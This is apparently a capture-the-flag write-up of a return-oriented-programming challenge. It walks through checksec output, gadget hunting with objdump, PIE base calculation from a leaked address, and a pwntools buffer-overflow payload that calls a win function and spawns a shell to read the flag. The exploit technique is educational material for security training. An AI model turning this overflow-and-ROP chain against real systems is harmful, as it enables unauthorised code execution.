# simple ROP

![alt text](image.png)

so this is a return oriented programming challenge

lets do a check

```
(pwn-venv) [shaurya@omen-arch simple-rop]$ checksec ./chal
[*] '/home/shaurya/Projects/shaurya_phase2/curated/binex/simple ROP/simple-rop/chal'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        PIE enabled
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
(pwn-venv) [shaurya@omen-arch simple-rop]$ 
```

awesome, no canary found

this is a simple exercise where we add the required arguments to our registers then call that function

so lets do it

# gadgets

i personally use grep to get my gadgets i dont use special tools, in this case we have a couple

```
(pwn-venv) [shaurya@omen-arch simple-rop]$ objdump -d ./chal -M intel | grep -B1 "pop.*rdi\|pop.*rsi\|pop.*rdx\|ret"
    1016:       48 83 c4 08             add    rsp,0x8
    101a:       c3                      ret
--
    1106:       49 89 d1                mov    r9,rdx
    1109:       5e                      pop    rsi
--
    1151:       0f 1f 80 00 00 00 00    nop    DWORD PTR [rax+0x0]
    1158:       c3                      ret
--
    1192:       66 0f 1f 44 00 00       nop    WORD PTR [rax+rax*1+0x0]
    1198:       c3                      ret
--
    11d3:       5d                      pop    rbp
    11d4:       c3                      ret
    11d5:       0f 1f 00                nop    DWORD PTR [rax]
    11d8:       c3                      ret
--
    11e4:       e9 77 ff ff ff          jmp    1160 <register_tm_clones>
    11e9:       5f                      pop    rdi
    11ea:       c3                      ret
    11eb:       5e                      pop    rsi
    11ec:       c3                      ret
    11ed:       5a                      pop    rdx
    11ee:       c3                      ret
--
    130d:       c9                      leave
    130e:       c3                      ret
--
    1363:       c9                      leave
    1364:       c3                      ret
--
    1396:       5d                      pop    rbp
    1397:       c3                      ret
--
    13a0:       48 83 c4 08             add    rsp,0x8
    13a4:       c3                      ret
```

great these are what we need to fill in for arguments

```
11e9:  5f  pop rdi
11ea:  c3  ret
11eb:  5e  pop rsi
11ec:  c3  ret
11ed:  5a  pop rdx
11ee:  c3  ret
```

so

```
pop_rdi = 0x11e9
pop_rsi = 0x11eb
pop_rdx = 0x11ed
```

we have our win function at
![alt text](image-1.png)

simple, add the buffer offset
`char buffer[64];`

[ 64 bytes buffer] + [ 8 bytes rbp ] + [ pop rdi gadget address ] + [ pop rsi ] + [ pop rdx ]

PIE is also involved but they're leaking the address anyways so it's fine

so calculate the base 

```py
win_addr = int(p.recvline().strip(), 16) # give me the win address
log.info(f"win() at {hex(win_addr)}")

base = win_addr - elf.symbols['win'] # check the offset of the base by subtracting the normal offset

pop_rdi = base + 0x11e9
pop_rsi = base + 0x11eb
pop_rdx = base + 0x11ed

OFFSET = 72  

payload  = b'A' * OFFSET
payload += p64(pop_rdi) + p64(0xdeadbeefcafebabe)
payload += p64(pop_rsi) + p64(0x1122334455667788)
payload += p64(pop_rdx) + p64(0xabcdabcdabcdabcd)
payload += p64(win_addr)
```

there we go 

```
[+] Opening connection to 34.170.146.252 on port 31640: Done
[*] win() at 0x55ccd53d01ef
[*] base at 0x55ccd53cf000
[*] Switching to interactive mode
Check 1 passed: param1 == 0xdeadbeefcafebabe
Check 2 passed: param2 == 0x1122334455667788
Check 3 passed: param3 == 0xabcdabcdabcdabcd
All checks passed! Spawning shell...
$ cat /flag.txt
Alpaca{A_ROP(Really_Outst4nding_Pet)_i5_an_A1paca!}$ 
```
